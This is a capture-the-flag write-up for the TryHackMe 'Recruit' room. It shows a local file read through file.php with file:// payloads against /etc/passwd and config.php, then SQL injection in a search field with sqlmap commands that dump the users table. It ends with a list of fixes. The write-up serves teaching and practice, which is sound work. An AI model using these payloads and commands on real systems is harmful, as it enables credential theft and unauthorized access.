> This writeup is available in two languages: **English** | [Português (Brasil)](writeup-pt-br.md)

# Recruit (TryHackMe)

Writeup for the [Recruit](https://tryhackme.com/room/recruitwebchallenge) room, from the first scan to the administrator login. Passwords, flags and answers are shown as `[REDACTED]`.

`YOUR_IP` is your VPN address (`ip a show tun0`), and `TARGET_IP` is the machine's address.

## Summary

| Step | What made it possible |
|---|---|
| Visitor → `hr` | Mail log exposed on the web and local file read through `file.php` |
| `hr` → admin | SQL injection in the dashboard's search field |

## Contents

1. [Recon](#1-recon)
2. [mail.log](#2-maillog)
3. [What file.php accepts](#3-what-filephp-accepts)
4. [Reading config.php](#4-reading-configphp)
5. [The search field](#5-the-search-field)
6. [From hr to admin with sqlmap](#6-from-hr-to-admin-with-sqlmap)
7. [Fixes](#7-fixes)

## 1. Recon

Before anything else, I added the machine's IP to `/etc/hosts`:

```bash
echo "TARGET_IP recruit.thm" | sudo tee -a /etc/hosts
```

![The machine's IP in /etc/hosts](../images/01-etc-hosts.png)

Now the scan:

```bash
rustscan -a TARGET_IP
```

![RustScan results](../images/02-rustscan.png)

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 62
53/tcp open  domain  syn-ack ttl 62
80/tcp open  http    syn-ack ttl 62
```

Port 22 is SSH, and without credentials it can wait. Port 53 is DNS and could hold some information, but I didn't need it to reach the flags. I started with port 80.

The site has two pages we can open without logging in, the main one and the API's FAQ:

![Main page, with the login form](../images/03-login.png)
![API FAQ](../images/04-api-faq.png)

The second one shows a possible attack vector, an endpoint that takes a URL:

```text
/file.php?cv=<URL>
```

Before touching it, I enumerated the rest of the site with gobuster:

```bash
gobuster dir -u http://recruit.thm/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

![Directories found by gobuster](../images/05-gobuster.png)

## 2. mail.log

Going through the paths it found, the most interesting one is `/mail/mail.log`. This is the part that stands out:

```text
As discussed during deployment:
- HR login credentials (username: hr) are currently stored in the application
  configuration file (config.php) for ease of access during
  the initial rollout phase.
- Administrator credentials are NOT stored in the application
  files and are securely maintained within the backend database.
```

It gives away the path to both flags. The username is `hr` and the password is in `config.php`. The administrator's is in the database.

I know where to go, but not how yet.

## 3. What file.php accepts

If `file.php` takes a URL, the first question is whether it fetches any URL. To find out, I started a server on my machine, in an empty folder, because this command exposes the current one:

```bash
python3 -m http.server 8000
```

![HTTP server waiting on port 8000](../images/06-http-server.png)

In another terminal, I asked the target to fetch a file from it:

```bash
curl -s -i "http://recruit.thm/file.php?cv=http://YOUR_IP:8000/teste"
```

![file.php's response to an http URL](../images/07-curl-http.png)

`file.php` answered `Only local files are allowed`, and nothing reached my server. It looks like the URL is rejected before the target even tries to connect.

My guess was that it only accepted files from its own site, so using its own address should be enough. I tested it with `mail.log`, which I already knew existed:

```console
$ curl -s -i "http://recruit.thm/file.php?cv=http://recruit.thm/mail/mail.log"
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 28
Content-Type: text/html; charset=UTF-8

Only local files are allowed
```

Same refusal, so the guess was wrong. What I knew so far:

| Test | Host | Scheme | Result |
|---|---|---|---|
| 1 | My machine | `http://` | Refused |
| 2 | The target itself | `http://` | Refused |

The host changed and nothing happened. The suspicion moves to the column that didn't change.

The application asks for a URL, but refuses `http://` and says it only accepts local files. I looked up whether there is a URL scheme for local files, and there is: `file://`, defined in [RFC 8089](https://www.rfc-editor.org/info/rfc8089/). The format is `file://host/path`. Since the host is almost always the machine itself, it is usually left out, which is why there are three slashes:

```console
$ curl -s -i "http://recruit.thm/file.php?cv=file:///etc/passwd"
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 13
Content-Type: text/html; charset=UTF-8

Access denied
```

The response changed from `Only local files are allowed` to `Access denied`. So `file://` was accepted, but `/etc/passwd` wasn't. Maybe only the site's folder is allowed.

## 4. Reading config.php

The server is Apache on Ubuntu, and its default folder is `/var/www/html`. Together with what `mail.log` told us, this is the file to ask for:

```text
http://recruit.thm/file.php?cv=file:///var/www/html/config.php
```

Why not open `/config.php` directly in the browser? Because the result is different:

| Access | What the server does | What comes back |
|---|---|---|
| `/config.php` | Apache hands it to PHP, which runs it | Only what the code prints |
| `file.php?cv=file:///...` | PHP reads the file as text | The source code, if reading is allowed |

![config.php source with hr's password](../images/08-config-php.png)

The password for `hr` is in the `$HR_PASSWORD` variable. Now it's just a matter of logging in and getting the first flag:

![Logging in as hr](../images/09-login-hr.png)
![hr's dashboard with the first flag](../images/10-flag-hr.png)

## 5. The search field

For the second flag I need to be admin. `mail.log` already said that this credential is in the database, and the `hr` dashboard has a candidate search field, which probably queries it. That's where I started.

The first test is to put a `'` in the field and see what comes back:

```text
SQL Error:
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '%'' at line 1
```

The quote broke the query, so what I type goes straight into the SQL. The error also tells us that the database is MySQL, and the leftover `%'` suggests a search like `LIKE '%text%'`.

## 6. From hr to admin with sqlmap

Instead of exploiting it by hand, I used sqlmap. The search field is behind the login, so the tool needs the session cookie. The simplest way to provide it is to save the whole request from Burp:

1. In Proxy → Intercept, I opened Burp's browser and left Intercept off.
2. In that browser, I logged in as `hr`. The Firefox session doesn't carry over.
3. I searched for the name of a candidate that exists, without the quote.
4. In Proxy → HTTP history, I right-clicked the search request, chose Copy to file, and saved it as `burp.txt`.

Copying the contents of the Raw tab into a file also works.

The name has to exist because some techniques compare the page with a result to the page without one. If the search starts out empty, the difference is harder to see.

```http
GET /dashboard.php?search=CANDIDATE_NAME HTTP/1.1
Host: recruit.thm
Cookie: PHPSESSID=[REDACTED]
```

The search parameter is `search`. With the file ready, I asked for the list of databases. `-r` reads the request from the file, cookie included:

```bash
sqlmap -r burp.txt --dbs
```

![Injection techniques and databases found](../images/11-sqlmap-dbs.png)

sqlmap confirmed the injection in `search` with four techniques, including `UNION` with 4 columns. Of the six databases, the application's is `recruit_db`:

```bash
sqlmap -r burp.txt -D recruit_db --tables
```

![Tables in recruit_db](../images/12-sqlmap-tables.png)

There are two tables, `candidates` and `users`. The one that matters is `users`:

```bash
sqlmap -r burp.txt -D recruit_db -T users --dump
```

![Contents of the users table](../images/13-sqlmap-users.png)

There is only one entry, the admin's. With that password, all that's left is going back to the login page and getting the last flag: `[REDACTED]`.

## 7. Fixes

- Move `mail.log` out of the site's folder.
- Don't let `file.php` take a URL. It can take the CV's ID and look the file up in a dedicated folder.
- Don't store passwords in `config.php`.
- Use prepared statements in the candidate search.
- Don't show MySQL errors to the user.
- Store the database passwords hashed.

## References

- [RFC 8089: The "file" URI Scheme](https://www.rfc-editor.org/info/rfc8089/)
- [File URI scheme](https://en.wikipedia.org/wiki/File_URI_scheme)
